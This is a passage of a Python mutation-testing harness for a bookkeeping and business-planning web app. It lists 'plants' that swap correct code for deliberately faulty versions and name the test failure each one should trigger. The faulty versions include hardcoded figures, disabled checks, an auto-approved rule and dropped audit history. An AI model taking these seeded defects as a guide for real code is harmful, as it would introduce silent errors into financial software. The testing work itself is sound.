         ('rawsel', '<sc-raw-select aria-label="Debit account" class="input" value="{{ bkkpVM.je.drAccount }}" sc-camel-on-change="{{ bkkpVM.je.setDr }}"><option value="">Select…</option><sc-for list="{{ bkkpVM.je.acctOptions }}" as="o" hint-placeholder-count="10"><option value="{{ o.code }}">{{ o.label }}</option></sc-for></sc-raw-select>', '<select aria-label="Debit account" class="input" value="{{ bkkpVM.je.drAccount }}" sc-camel-on-change="{{ bkkpVM.je.setDr }}"><option value="">Select…</option><sc-for list="{{ bkkpVM.je.acctOptions }}" as="o" hint-placeholder-count="10"><option value="{{ o.code }}">{{ o.label }}</option></sc-for></select>', 'ledger: the Debit account drop-down holds'),
         ('firmrec', "Object.keys(S).forEach(k => { if (!STRUCT.has(k)) S[k] = zero(S[k]); });", "void STRUCT;", 'ledger: the customer book file carries firm records'),
         ('replabel', "t = String(t == null ? '' : t); if (Component.BOOKMODE !== 'customer') return t;", "t = String(t == null ? '' : t); return t;", 'ledger: the customer report library still reads'),
         ('persist', "/* DashRite's catalog never merges into a customer book */ const out = Object.assign({}, data);", "/* DashRite's catalog never merges into a customer book */", 'ledger: a load step threw'),
         ('fin0', "if (Component.BOOKMODE !== 'customer') return F; return Object.keys(F).reduce(", "if (true) return F; return Object.keys(F).reduce(", 'ledger: the customer book reads the firm finance plan'),
         ('vehicle', '<sc-if value="{{ bkFirm }}"><div class="card elev-sm" style="gap: var(--space-2);"><div class="card-kicker">Vehicle deduction — actual vs standard mileage</div>', '<sc-if value="{{ bkCust }}"><div class="card elev-sm" style="gap: var(--space-2);"><div class="card-kicker">Vehicle deduction — actual vs standard mileage</div>', 'ledger: customer screens carry firm wording'),
         ('planhome', ".concat([['Planning', _pl]]); }", "; }", 'ledger: the customer book lists no Planning home'),
         ('guard', "if (Component.BOOKMODE !== 'customer') return true; v = String(v || ''); if (!v) return true; const c = Component.DR_TWINS[v] || v;", "return true; const c = '';", 'ledger: a customer book opens a firm screen'),
         ('planfig', "if (Component.BOOKMODE === 'customer') return this._custFinplan(s, { M: M, today: TODAY_ISO });", "", 'ledger: a fresh customer Planning screen carries an internal feature or a figure'),
         ('ownerlabel', "(r && r.who === 'Founder') ? Object.assign({}, r, { who: 'Owner' })", "(r && r.who === 'Founder ') ? Object.assign({}, r, { who: 'Owner' })", 'ledger: a customer audit line reads Founder'),
         ('cardname', "(a && a.code === '2210') ? { name: 'Credit card payable' }", "(a && a.code === '221X') ? { name: 'Credit card payable' }", 'ledger: customer screens carry firm wording'),
         ('lockrec', "const _clRec = _clSS.has ? !!_clSS.tied : (", "const _clRec = false ? !!_clSS.tied : (", 'books: a zero difference with statement lines missing reads'),
         ('lockgate', "if (!_isLocked && !_clAllDone) { const _open =", "if (false) { const _open =", 'books: the Audit trail locked a period'),
         ('stmtsig', "Z.tied ? 'clear' : 'tripped', '', 'Open Reconcile under Dash Books", "'clear', '', 'Open Reconcile under Dash Books", 'books: the statement signal reads'),
         ('homecard', "const three = open.concat(acts).slice(0, 3).map(", "const three = open.concat(acts).slice(0, 2).map(", 'decide: a standalone home shows'),
         ('custfirmrpt', "const _rpOk = id => !(Component.BOOKMODE === 'customer' && Component.REPORTS_FIRM.has(id));", "const _rpOk = id => true;", 'ledger: the customer report library lists a firm report'),   # Item 531 Pass 9: the firm's own reports reach a customer's list
         ('custtypedplan', "rows: [row('Annual target', M2(f.year), 1)", "rows: [row('Annual target', M2(63750), 1)", 'ledger: a customer report shows what is not the customer book'),   # Item 531 Pass 9: a typed plan figure on a customer report
         ('custplanread', "const draw = Number(f.draw) || 0, fixed", "const draw = 0, fixed", 'ledger: a customer plan report does not read Finance settings'),   # Item 531 Pass 9: break-even stops reading the owner draw
         ('custrevplan', "qExp = sum(ex, qa, qb), qPlan = planQ(Y, qi);", "qExp = sum(ex, qa, qb), qPlan = 9000;", 'ledger: a customer Period review or closing pack shows'),   # Item 531 Pass 9: a typed plan on a customer review
         ('custpack', "['Revenue target (Finance settings)', M(f.year)]", "['Revenue target (Finance settings)', M(63750)]", 'ledger: a customer Period review or closing pack shows'),   # Item 531 Pass 9: a typed figure on the customer year-end pack
         ('heldscr', "if (Component.CUST_HELD.has(c) || Component.CUST_HELD.has(v) || /^bkx/.test(c) || /^bkx/.test(v)) return false;", "void 0;", 'ledger: a screen a customer book can open shows what is not the customer book'),
         ('heldrev', "const _revHeld = Component.BOOKMODE === 'customer' && [", "const _revHeld = false && [", 'ledger: a customer Period review or closing pack shows'),
         ('homefold', "saFoldCls: (this.__saF.on && this.__saF.folded) ? 'sa-folded' : '',", "saFoldCls: '',", 'decide: a standalone home does not fold'),
         ('todaytop', '<div class="card rb-welcome" role="region" aria-label="Welcome" style="max-width: 1180px; margin-bottom: var(--space-3);">', '<div class="card rb-welcome" role="region" aria-label="Welcome" style="display: none; max-width: 1180px; margin-bottom: var(--space-3);">', 'decide: Today does not open on the Welcome card'),   # Item 535: the Welcome card is taken off the screen
         ('todayedge', '<div class="card rb-welcome" role="region" aria-label="Welcome" style="max-width: 1180px; margin-bottom: var(--space-3);">', '<div class="card rb-welcome" role="region" aria-label="Welcome" style="max-width: 560px; margin-bottom: var(--space-3);">', 'decide: the Welcome card, the rhythm row and the one-result card on Today do not share their edges'),   # Item 535: the Welcome card goes back to its old width
         ('rhythm', "g('quarter', 'Quarter', 'each quarter', ", "g('quarter', 'Quarterly', 'each quarter', ", 'decide: the rhythm boxes on Today read'),   # Item 535: one box takes its old name
         ('todaybrain', '<div class="card elev-sm bmap-card bmap-home" role="region" aria-label="Dash Brain, live" style="max-width: 1180px; margin-bottom: var(--space-3); gap: var(--space-2);">', '<div class="card elev-sm bmap-card bmap-home" role="region" aria-label="Dash Brain, live" style="display: none; max-width: 1180px; margin-bottom: var(--space-3); gap: var(--space-2);">', 'decide: the Brain card does not sit directly under the Welcome card on Today'),   # Item 535 Pass 2: the Brain card is taken off the screen
         ('todayone', '<div class="card elev-sm dash-onething" role="region" aria-label="The one thing today" style="', '<div class="card elev-sm dash-onething" role="region" aria-label="The one thing today" style="display: none; ', 'decide: The one thing today does not sit directly under the Brain card on Today'),   # Item 535 Pass 3: that box is taken off the screen
         ('todaylast', '<div class="card elev-sm dash-backup" role="region" aria-label="Back up the book" style="', '<div class="card elev-sm dash-backup" role="region" aria-label="Back up the book" style="display: none; ', 'decide: Back up the book is not the last box on Today'),   # Item 535 Pass 3: the backup box is taken off the screen
         ('todayq1', '<div class="card elev-sm dash-q1" role="region" aria-label="Q1 2027 revenue" style="', '<div class="card elev-sm dash-q1" role="region" aria-label="Q1 2027 revenue" style="display: none; ', 'decide: the Q1 2027 revenue box does not sit right after the month figures on Today'),   # Item 535 Pass 4: the quarter box is taken off the screen
         ('todayfollow', '<div class="card elev-sm dash-followups" role="region" aria-label="Follow-ups" style="', '<div class="card elev-sm dash-followups" role="region" aria-label="Follow-ups" style="display: none; ', 'decide: the Follow-ups box is not the box right before Back up the book on Today'),   # Item 535 Pass 4: the Follow-ups box is taken off the screen
         ('brainsmall', '<sc-for list="{{ homeMapVM.nodes }}" as="n" hint-placeholder-count="20"><g class="bmap-node" data-id="{{ n.id }}" sc-camel-on-click="{{ n.go }}" style="cursor: pointer;"><rect x="{{ n.rx }}" y="{{ n.ry }}" width="{{ n.w }}" height="{{ n.h }}" rx="22" fill="#121a30" stroke="{{ n.stroke }}" stroke-width="2"></rect><text class="bmap-label" x="{{ n.tx }}" y="{{ n.ty }}" font-size="15.8"', '<sc-for list="{{ homeMapVM.nodes }}" as="n" hint-placeholder-count="20"><g class="bmap-node" data-id="{{ n.id }}" sc-camel-on-click="{{ n.go }}" style="cursor: pointer;"><rect x="{{ n.rx }}" y="{{ n.ry }}" width="{{ n.w }}" height="{{ n.h }}" rx="19" fill="#121a30" stroke="{{ n.stroke }}" stroke-width="1.8"></rect><text class="bmap-label" x="{{ n.tx }}" y="{{ n.ty }}" font-size="11"', 'decide: the Brain card words on Today read'),   # Item 539: the words go back to small
         ('braintips', '<sc-for list="{{ homeMapVM.nodes }}" as="n" hint-placeholder-count="20"><g class="bmap-tip"', '<sc-for list="{{ homeMapVM.nodes }}" as="n" hint-placeholder-count="20"><g class="bmap-tipx"', 'decide: the Brain card on Today carries 0 hover cards'),   # Item 539: the hover cards are lost
         ('todaylines', 'Council ring · {{ homeMapVM.council.note }}</div></sc-if></div></sc-if>', 'Council ring · {{ homeMapVM.council.note }}</div></sc-if><div style="font-size: 12px;">{{ homeMapVM.q3 }}</div></div></sc-if>', 'decide: the Brain card on Today carries text under the picture'),   # Item 536: the list of unread areas is put back under the picture
         ('vaguelabel', 'sc-camel-on-click="{{ r.jump }}" class="btn btn-ghost" style="font-size: 12px;">Go to <span class="drn-to" style="display: inline-block; max-width: 24ch; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; vertical-align: bottom;">{{ r.jumpTo }}</span></button>', 'sc-camel-on-click="{{ r.jump }}" class="btn btn-ghost" style="font-size: 12px;">Go</button>', 'crm: a control reads only'),   # Item 539 Pass 3: a named control goes back to a bare word
         ('emptylabel', ", jumpTo: r.go ? self._drTitle(r.go) : ''", '', 'crm: a control on onething names no target'),   # Item 539 Pass 3: a named control loses its target
         ('leadtyped', '...(ls => ({ score: String(ls.score), band: ls.band, scoreWhy: ls.why, scoreCls:', "...(ls => ({ score: '82', band: ls.band, scoreWhy: ls.why, scoreCls:", 'crm: a lead score does not agree with its parts'),   # Item 539 Pass 4: a lead score is typed, not worked out
         ('ruleauto', 'const SHOW = 12;', "const SHOW = 12; if (props.length && !(s.ruleLog || []).length) setTimeout(() => record(props[0], 'approved'), 0);", 'crm: a rule acted before anyone approved it'),   # Item 539 Pass 4: a rule acts without approval
         ('ticketdue', 'const due = new Date(opened.getFullYear(), opened.getMonth(), opened.getDate() + DUE[pr]);', 'const due = new Date(2026, 11, 31);', 'crm: a new High ticket is due by'),   # Item 539 Pass 4: a ticket due-by is typed
         ('typedplan', 'ebitda: 0, cash: _cf.reserveTarget, ar: 0, pipe: 0 }', 'ebitda: 0, cash: 49119, ar: 0, pipe: 0 }', 'crm: the Cash target on Company performance reads'),   # Item 539 Pass 6: a typed target is put back on Company performance
         ('phonemap', '@media (max-width: 640px) { .bmap-wrap { display: none; } .bmap-phone { display: block; }', '@media (max-width: 640px) { .bmap-wrap { display: none; } .bmap-phone { display: none; }', 'brainmap: the phone map shows'),   # Item 539: the phone draws no Brain map
         ('phonehead', ' main > header > div:last-child { width: 100%; justify-content: flex-start !important; flex-wrap: nowrap !important; overflow-x: auto; scrollbar-width: none; padding-bottom: 2px; }', ' main > header > div:last-child { width: 100%; }', 'phone: the header stands too tall'),   # Item 540: the header tools wrap again
         ('phonetext', ' main .card-kicker, main .tag, main .rag-pill,', ' main .x-card-kicker, main .x-tag, main .x-rag-pill,', 'phone: text under 11 px'),   # Item 540: small type comes back
         ('phonetaps', ' main button { min-height: 36px !important; } main .btn { min-height: 40px !important; } main .btn-chip, main .btn-sm { min-height: 34px !important; }', '', 'phone: buttons under 32 px'),   # Item 540: tap targets shrink back
         ('phonecards', "t.classList.add('pc-cards'); }); /* Item 548 Pass 3", "void 0; }); /* Item 548 Pass 3", 'phone: a table wider than the phone stays a table'),   # Item 540: wide tables stay tables
         ('phonedesk', 'applies at 640 px wide or less, so the web version is untouched. */ @media (max-width: 640px) {', 'applies at 640 px wide or less, so the web version is untouched. */ @media (min-width: 0px) {', 'phone: the web version at 1400 px'),   # Item 540: a phone rule reaches the web version
         ('phonenext', ' #drNext { flex-wrap: nowrap !important; overflow-x: auto; margin: 6px 8px !important; padding: 6px 8px !important; scrollbar-width: none; }', '', 'phone: the Continue bar stands too tall'),
         # Item 548 plants 85 to 91, each on its own copy and read by the step its catch text names
         ('i1099seat', "threshold: _c1 ? (thr == null ? 'Not run \\u2014 not set in Finance settings; '", "threshold: _c1 ? (thr == null ? 'Not run \\u2014 threshold not declared on Tune the Seat; '", 'ledger: the customer 1099 screen names Tune the Seat'),   # plant 85: the customer 1099 screen names a firm screen again
         ('custsuta', "const pct = cust ? num(y.sutaRate) : 2.7, base = cust ? num(y.sutaBase) : 7000", "const pct = 2.7, base = 7000", 'statutory: a fresh customer book states a state unemployment rate'),   # plant 86: a customer book types Florida's 2.7%
         ('ret23500', "Math.min(_T.k401, netAdj)", "Math.min(23500, netAdj)", 'statutory: the retirement panel no longer reads'),   # plant 87: last year's 401(k) deferral typed back
         ('s179typed', "row('§179 ' + _T5.year + ' limit', M2(_T5.s179), 0)", "row('§179 ' + _T5.year + ' limit', M2(2560000), 0)", 'statutory: a section 179 limit typed into a screen'),   # plant 88: the section 179 limit typed into the Startup report
         ('todayphone', ".m-scroll:has(> .rb-welcome) > .dash-followups { order: -2; } ", "", 'phone: Today at 390 px does not lead with'),   # plant 89: the follow-ups fall back to the foot of Today on a phone
         ('todaydesk', 'td[data-label=""]::before { content: none; } main .pc-chart', 'td[data-label=""]::before { content: none; } } @media (min-width: 0px) { main .pc-chart', 'phone: Today at 1400 px is no longer in its desktop order'),   # plant 90: the phone order of Today reaches the web version
         ('chartsmall', "if (min === null || min >= 11) return; g.dataset.pcw", "if (true) return; g.dataset.pcw", 'phone: chart text under 11 px'),
         # Item 549 plants 94 and 95
         ('todaytk', "const q = this._ticketsVM(s); const open = q.rows.filter(r => r.status !== 'Closed');", "const q = this._ticketsVM(s); const open = [];", 'crm: the Tickets box on Today reads'),   # plant 94: Today's Tickets box stops reading the queue
         ('todaytkphone', ".m-scroll:has(> .rb-welcome) > .dash-todaytk { order: -1; } ", "", 'phone: the Tickets box on Today at 390 px does not follow the follow-ups'),
         ('riskcount', "const risks = RK.filter(r => yes(e[r[0]]));", "const risks = RK.filter(r => yes(e[r[0]])).slice(1);", 'talent: the at-risk list reads'),   # plant 96: the risk count stops adding up
         ('emptysucc', "noSucc: Rl.filter(r => !r.succ),", "noSucc: Rl.filter(r => false),", 'talent: a role with no named successor is not listed'),   # plant 97: an Empty successor reads as covered
         ('benchcount', "bench: P.filter(p => !p.left && p.readyFor && p.readyFor === nz(role)).length", "bench: 0", 'talent: the bench reads'),   # plant 98: a ready successor stops counting toward the bench
         ('backupexp', "exposed: tags.length >= 2 && !backup && !left", "exposed: tags.length >= 2 && !left", 'talent: the exposure list reads'),   # plant 99: the exposure list ignores the backup
         ('prinolive', "const priNoLive = pri.filter(p => !ini.some(x => !x.done && match(x.ties, p.text)));", "const priNoLive = [];", 'strategy: a priority with no initiative is not flagged'),   # plant 100
         ('actowner', "const actBad = act.filter(x => !x.owner || !/^\\d{4}-\\d{2}-\\d{2}$/.test(x.due));", "const actBad = [];", 'strategy: an action with no owner and no date passes'),   # plant 101
         ('custchain', "return key === 'strchain' && Component.BOOKMODE !== 'customer' && !(k && k.seeded)", "return key === 'strchain' && !(k && k.seeded)", 'strategy: a DashRite strategy line shows in a customer book'),   # plant 102
         ('phoneoff', '<label class="x473-check" style="flex: 1 1 260px; min-width: 0;', '<label class="x473-check" style="flex: 0 0 560px; min-width: 560px;', 'talent: at 390 px'),
         ('victoryback', "{ level: 'Core values', text: 'Respect, Integrity, Teamwork, Excellence.' }", "{ level: 'Core values', text: 'Respect, Integrity, Teamwork, Excellence. One meaningful victory at a time.' }", 'retired: the retired line'),   # plant 104: the retired line comes back in the firm's chain
         ('herebacks', 'Thank you. The Dash Starts Now!', 'Thank you — the dash starts here.', 'retired: the retired line'),
         ('q1back', 'static FIN27 = {"q1": "18000",', 'static FIN27 = {"q1": "12000",', 'finset: fresh quarters read'),   # plant 106 (Item 551): the first quarter falls back to $12,000
         ('i551skip', "const c = (data.connectors && typeof data.connectors === 'object') ? data.connectors : {}; if (c.i551Filed) return data;", "const c = (data.connectors && typeof data.connectors === 'object') ? data.connectors : {}; return data;", 'finset: a saved book holding 12000 opens'),   # plant 107 (Item 551): the load step is switched off   # plant 105: the old line comes back on the receipt   # plant 103: a new screen runs off a phone   # plant 95: the Tickets box falls to the foot of Today on a phone   # plant 91: a chart is left shrunk on a phone   # Item 540: the Continue bar grows back
         ('chainsrc', "amount: a, src }]), audit: audit(st, nid + ' made from '", "amount: a }]), audit: audit(st, nid + ' made from '", 'erp552: the chain'),   # plant 108 (Item 552)
         ('creditcap', "if (a > bal + 0.005) { self.flash('Not issued — '", "if (false) { self.flash('Not issued — '", 'erp552: a credit above the open balance'),   # plant 109 (Item 552)
         ('creditbal', '- this._invReceived(i) - this._invCredited(i)) * 100) / 100); }', '- this._invReceived(i)) * 100) / 100); }', 'erp552: after the credit'),   # plant 110 (Item 552)
         ('weighted', "M(deals.reduce((a, d) => a + d.value * p, 0)) + ' weighted'", "M(deals.reduce((a, d) => a + d.value, 0)) + ' weighted'", 'erp552: the column total'),   # plant 111 (Item 552)
         ('histoff', 'hist: (Array.isArray(x.hist) ? x.hist : []).concat([{ from, to: dest, at: this.stamp() }])', 'hist: x.hist', 'erp552: the stage history'),   # plant 112 (Item 552)
         ('potol', 'const tol = Math.max(T.floor, (po || 0) * T.pct / 100);', 'const tol = 0;', 'erp552: the three-way match reads'),   # plant 113 (Item 552)
         ('potoday', "if (!Q || !Q.bad.length) return { show: false, top: [], line: '' };\n    const n = Q.bad.length;", "if (true) return { show: false, top: [], line: '' };\n    const n = Q.bad.length;", 'erp552: Today shows no purchase-order flag'),   # plant 114 (Item 552)
         ('palrec', '      ...this._recordHits(s), /* Item 552', '      ...[], /* Item 552', 'erp552: Ctrl+K'),   # plant 115 (Item 552)
         ('dsoinf', "const dsoDays = (netRevenue > 0.005 && paidIn553 > 0.005) ? Math.max(0, arTotal / (netRevenue / daysElapsed)) : null;", "const dsoDays = arTotal / (netRevenue / daysElapsed);", 'i553: invoices Blended DSO'),   # plant 116 (Item 553)
         ('planyr', "static planYear(f, y) { if (y === 2026) return Component.plan26(f).reduce((a, x) => a + x, 0);", "static planYear(f, y) { if (y === 2026) return 68250;", 'i553: the dashboard year plan'),   # plant 117 (Item 553)
         ('stagethrow', "const slaBreach = s.deals.filter(d => d.since > (stageCfg[d.stage] || [null, 0, Infinity])[2]);", "const slaBreach = s.deals.filter(d => d.since > stageCfg[d.stage][2]);", 'i553: the stage guard'),   # plant 118 (Item 553)
         ('projgoal', "_goal553 = n('goal') || Component.planYear(_pf553, 2026)", "_goal553 = n('goal') || 169250", 'i553: projector gap to goal'),   # plant 119 (Item 553)
         ('winnan', "label, value: Number.isFinite(_v) ? fmt(_v) : 'Blind',", "label, value: fmt(_v),", 'i553: sales analytics'),   # plant 120 (Item 553)
         ('kitlive', "if (say) live.textContent = txt + '. ' + meta; return true; };", "return true; };", 'i553: the chart kit: the screen-reader line'),   # plant 121 (Item 553 Pass 3)
         ('kittab', "{ svg.setAttribute('tabindex', '0'); svg.setAttribute('data-dr-tab', '1'); }", "{}", 'i553: the chart kit: a Live charts engine chart is not reachable'),   # plant 122
         ('kithid', "const _hid = !!svg.closest('[aria-hidden=\"true\"]');", "const _hid = false;", 'brainmap: faults brainmap: accessibility aria-hidden-focus'),   # plant 131 (Item 553 Pass 3 repair)
         ('kittap', "if (e.pointerType === 'mouse') return; const m = e.target", "return; const m = e.target", 'i553: the chart kit: a tap'),   # plant 123
         ('kitcursor', "forEach(m => { m.style.cursor = 'help';", "forEach(m => { m.style.cursor = 'pointer';", 'i553: the chart kit: engine marks show a pointer'),   # plant 124
         ('closegate', "return { label: 'Every reconciliation ties to its source', done: !_rf.length,", "return { label: 'Every reconciliation ties to its source', done: true,", 'i553: the close ticks the reconciliation step'),   # plant 125 (Item 553 Pass 4)
         ('tiememo', "const memo = false;   /* Item 553 Pass 11", "const memo = /^1100\\b/.test(String(name));   /* Item 553 Pass 11", 'i553: How it ties revenue state'),   # plant 126 (re-laid in Pass 11: the cash-basis memo comes back)
         ('tiepo', "badPo = pos.filter(e => this._poMatch(e).bad);", "badPo = [];", 'i553: How it ties payables reads'),   # plant 127
         ('belladso', "if (open.length) return 'DSO is Blind: '", "if (false) return 'DSO is Blind: '", 'bella40: book answer "what is my DSO"'),   # plant 128 (Item 553 Pass 5)
         ('bellatarget', "const _n = _tq ? Number((_F.q || [])[Number(_tq[1]) - 1]) : Number(_F.year);", "const _n = _tq ? 12000 : Number(_F.year);", 'bella40: book answer "what is my Q1 target"'),   # plant 129
         ('bellarate', "(Number(taxRate) <= 1 ? Math.round(Number(taxRate) * 1000) / 10 : taxRate)", "taxRate", 'bella40: book answer "what is my tax set-aside"'),   # plant 130
         ('arspine', "const o = this._stampAudit(st, this._ar553(st, this._expRekey(st, p(st))), si);", "const o = this._stampAudit(st, this._expRekey(st, p(st)), si);", 'ar553: after Send invoice'),   # plant 132 (Item 553 Pass 11): invoices post nothing at issue
         ('arpaycr', "const income = (inv.ar553 && Number(inv.ar553.amt) > 0) ? '1100' : (", "const income = (false) ? '1100' : (", 'ar553: after Record payment'),   # plant 133: the payment credits revenue again
         ('ardeprel', "if (!f || !/^Final/i.test(String(f.type || ''))) return;", "if (true) return;", 'ar553: after the final invoice'),   # plant 134: the deposit never leaves 2200
         ('arpdfnr', "if (e && /^PDF software/.test(String(e.merchant || '')) && Math.abs(Number(e.amount) - 19.99) < 0.005 && /^not recorded$/i.test(String(e.paid || '').trim())) { n++; return Object.assign({}, e, { paid: 'Owner-paid' }); }", "if (false) { n++; }", 'ar553: the PDF software charge reads'),   # plant 135 (paired: step 4 of #190 puts Not recorded back)
         ('araccform', "const months = Math.max(0, (n.getFullYear() - 2026) * 12 + n.getMonth() - 11);", "const months = Math.max(0, (n.getFullYear() - 2026) * 12 + n.getMonth() - 7);", 'ar553: the compliance accrual reads'),
         # Plants 137 to 142 (9 Dec 2026, reset 23 Dec 2026): the seven seats
         ('frxnine', "_frxSeatIds() { return ['CRO', 'CMO', 'COO', 'CFO', 'CHRO', 'CTO', 'COS']; }", "_frxSeatIds() { return ['CEO', 'CRO', 'CMO', 'COO', 'CFO', 'CHRO', 'CTO', 'COS']; }", 'frx554: the seat registry reads'),   # plant 137: a seat outside the seven comes back into the registry
         ('frxcroback', "      frxcro: ['Dash Fractionals", "      frxceo: ['Dash Fractionals \\u00b7 CEO seat', 'x'],\n      frxcro: ['Dash Fractionals", 'frx554: the app still names frxceo'),   # plant 138: a seat outside the seven comes back into the titles
         ('frxciocold', "      CRO: [P('The pipeline has no coverage", "      CRO0: [P('The pipeline has no coverage", 'frx554: the CRO cold read carries'),   # plant 139: the CRO workspace loses its cold read
         ('frxlegal', '["Fractional Chief Human Resources Officer", "Monthly", "$2,700–$6,750 monthly"], ', '["Chief Legal Counsel seat, licensed attorney", "Monthly", "$4,000–$8,000 monthly"], ["Fractional Chief Human Resources Officer", "Monthly", "$2,700–$6,750 monthly"], ', 'frx554: the catalog still carries'),   # plant 141: the legal seat comes back into the catalog
         ('frxseven', "sec('The ' + SEATS.length + ' seats \\u00b7 '", "sec('The six seats \\u00b7 '", 'frx554: frxhub says'),
         ('legalclear', "(kdOver.length || kdBare.length) ? 'tripped' : 'clear'", "'clear'", 'Brain signal plants failed: {"bad":["B:legaldates=Clear"'),   # plant 143 (Item 553 Pass 8): a past-due filing reads clear
         ('contraclear', "ctOpen.length ? 'tripped' : 'clear'", "'clear'", 'Brain signal plants failed: {"bad":["B:dealcontra=Clear"'),   # plant 144: an open contradiction reads clear
         ('mentorclear', "stale.length ? 'tripped' : 'clear'", "'clear'", 'Brain signal plants failed: {"bad":["B:mentorsess=Clear"'),
         ('rtmerge', "const st = this._replaceBook(this._est1044Load(j.state || j)); delete st.modal; this.setState(st); this.flash('Restored from ' + f.name);", "const st = this._est1044Load(j.state || j); delete st.modal; this.setState(st); this.flash('Restored from ' + f.name);", 'roundtrip: the planted marker lingers'),   # plant 146 (Item 553 Pass 9): a restore merges into the open book again
         ('rtloss', "const st = this._replaceBook(this._est1044Load(j.state || j)); delete st.modal; this.setState(st); this.flash('Restored from ' + f.name);", "const st = this._replaceBook(this._est1044Load(j.state || j)); delete st.modal; delete st.posts; this.setState(st); this.flash('Restored from ' + f.name);", 'roundtrip: the planted book read back differs in'),
         ('bellatie', "const ex = (ex0.length ? ex0 : ix.filter(e => e.n === n || e.n === 'the ' + n || 'the ' + e.n === n)).sort((x, y) => (rk(x) - rk(y)) || ((x.path === 'standalone') - (y.path === 'standalone')));", "const ex = (ex0.length ? ex0 : ix.filter(e => e.n === n || e.n === 'the ' + n || 'the ' + e.n === n)).sort((x, y) => (rk(x) - rk(y)) || ((y.path === 'standalone') - (x.path === 'standalone')));", 'bellaall: Bella opened'),   # plant 148 (Item 553 Pass 7; re-laid Item 572): a standalone's short name takes a screen's own title. Item 572: laid as the standalone ranked first, since the index order alone (Client portal at 114, the standalone at 328) left the removed sort unread on run 49045732193
         ('custnav', "if (this._bellaHere(_q)) return; this._copilotQA = this._bellaBookQA(_q, s) || this._booksCopilot(_q, s);", "this._copilotQA = this._booksCopilot(_q, s);", 'bellaall: Bella opened'),   # plant 149: the customer book's Ask control cannot open a screen. Re-laid 13 Dec 2026 (Item 573c): removing _bellaHere alone left _bellaPre's own open path, so 55 of 56 screens still opened locally and all 56 on run 49077487048; laid now as the Ask control losing Bella to the copilot, which opens nothing (1 of 58 opened)
         ('custqa', "this._copilotQA = this._bellaBookQA(_q, s) || this._booksCopilot(_q, s);", "this._copilotQA = this._booksCopilot(_q, s);", 'bellaall: the customer-book calculator read'),
         ('foldnone', "const want = (fold && i >= FOLD) ? '1' : null;", "const want = null;", 'vmode: Simple on'),   # plant 151 (Item 553 Pass 6): Simple folds nothing
         ('traceoff', "e.preventDefault(); e.stopPropagation(); open(top); }, true);", "e.preventDefault(); e.stopPropagation(); }, true);", 'vmode: Trace by click'),   # plant 152 (Pass 7): a pressed card opens no trace
         ('simplelost', "try { localStorage.setItem(LS, 'simple'); } catch (e) {}", "", 'vmode: Simple did not survive a reload'),
         ('demonoseed', "if (!saved && Component.DEMO) setTimeout(() => { try { this._demoSeed(); } catch (e) {} }, 0);", "", 'demo: the demo book reads'),   # plant 154 (Item 553 Pass 9): the demo opens empty
         ('demostore', "Component.DEMO ? 'dashbooks.demo.v1' :", "Component.DEMO ? 'dashbooks.customer.v1' :", 'demo: the demo book is not in its own store'),
         ('stkinterest', "const p = String(power || '') === 'High', i = String(interest || '') === 'High';", "const p = String(power || '') === 'High', i = String(power || '') === 'High';", 'stake: the grid reads'),   # plant 156 (Item 556): the quadrant ignores interest
         ('stk14', "due: quad === 'Manage closely' && (days === null || days > 14)", "due: quad === 'Manage closely' && days === null", 'stake: a Manage closely person touched 20 days ago is not due'),   # plant 157: the 14-day rule is off
         ('stktouch', "Object.assign({}, x, { last: today, tch: '' })", "Object.assign({}, x, { tch: '' })", 'stake: Touched today does not clear the flag'),   # plant 158: a touch does not clear the flag
         ('swotblind', "backed: P.filter(p => !p.blind)", "backed: P", 'stake: SWOT reads'),   # plant 159: a Blind point counts as backed
         ('strqtyped', "const ans = QS.filter(q => String(r[q[0]] || '').trim());", "const ans = QS.slice(0, 10);", 'stake: three answers read'),   # plant 160: the answered count is typed
         ('strqdue', "overdue: days !== null && days > 92", "overdue: false", 'stake: a review dated 100 days ago does not read overdue'),   # plant 161: an overdue review is not flagged
         ('onepager556', "const out = [row('SWOT with evidence',", "const out = []; return out; [row('SWOT with evidence',", 'stake: the Strategy one-pager does not carry'),
         ('firmdec560', "const veto = v > B.half || (Math.abs(v - B.half) < 0.001 && e.chief === 'Backs the veto');", "const veto = false;", 'i560: firmdec veto out reads'),   # plant 163: the firm decision ballot never reads a Board veto
         ('stalesave', "if (this.__stale) { this.flash('This book was saved from another Dash tab after this one opened. Reload this tab to continue: nothing here was written over it.'); return; }   /* Item 573 */\n        if (Component.STORE === this.__seenKey) {", "if (false) {", "staletab: the stored book lost"),   # plant 165 (Item 573): an older tab writes over a newer book again
         ('staleauto', "window.addEventListener('beforeunload', () => { try { if (!this.__stale) localStorage.setItem(Component.AUTOSAVE,", "window.addEventListener('beforeunload', () => { try { localStorage.setItem(Component.AUTOSAVE,", "staletab: the older tab wrote its book into the autosave"),   # plant 166: a stale tab writes its book into the autosave on close
         ('staleold', "if (cur && cur.tab !== this.__tab && String(cur.savedAt || '') > String(this.__seenAt || ''))", "if (cur && cur.tab && cur.tab !== this.__tab && String(cur.savedAt || '') > String(this.__seenAt || ''))", "staletab: an unstamped save from an older Dash was written over"),   # plant 167 (Item 573b): a save from an older Dash, which carries no tab id, is written over again
         ('staleopen', "_canon(v) { return JSON", "_canon(v) { return Math.random() + JSON", "staletab: opening a second tab stopped the first from saving"),   # Item 662: an unchanged book is written again on opening, so a second tab stops the first from saving
         ('ask560', "filter(x => x.sc >= Math.min(2, W.length))", "filter(x => x.sc >= 99)", 'i560: Ask the Brain does not name T1')]   # plant 164: Ask the Brain answers nothing from the rules on file   # plant 162: the one-pager drops SWOT and the review   # plant 155: the demo writes into a customer company's store   # plant 153: the Simple choice is forgotten on reload   # plant 150: the customer book loses Bella's book answers   # plant 147: a restore drops a store   # plant 145: a pair unseen for 40 days reads clear   # plant 142: a seat count is typed   # plant 136: the accrual counts from August formation again
    if names: return [p[0] for p in P]
    if shard is not None: P = P[shard[0]::shard[1]]
    if only: P = [x for x in P if x[0] in only]   # Item 553: run named plants alone, for a pass that adds plants
    got = {}
    for name, old, new, want in P:
        tmp = tempfile.mkdtemp(prefix='books-plant-'); copy = os.path.join(tmp, 'repo')
        shutil.copytree(ROOT, copy, ignore=shutil.ignore_patterns('.git', '__pycache__', 'node_modules'))
        ix = os.path.join(copy, 'index.html'); pre, src, post = decode(open(ix, encoding='utf-8').read()); assert src.count(old) == 1, name
        open(ix, 'w', encoding='utf-8').write(encode(pre, src.replace(old, new), post))
        srv, base = serve(copy)
        try: f = _plant_step(want)(copy, base, tmp)   # Item 531 Pass 6: the step is read from the catch text, never from a typed list of names
        finally: srv.shutdown()
